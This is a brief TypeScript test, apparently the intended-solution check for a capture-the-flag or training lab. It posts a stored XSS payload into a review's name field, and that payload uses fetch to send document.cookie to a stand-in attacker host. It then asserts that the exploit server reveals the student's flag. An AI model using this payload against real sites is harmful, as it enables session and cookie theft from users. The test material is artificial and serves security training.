import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.post('/site/reviews', {
    name: '<img src=x onerror="fetch(`https://exploit.attacker.example/c?`+document.cookie)">',
    text: 'ok',
  });
  const r = await c.post('/exploit-server/deliver', {});
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
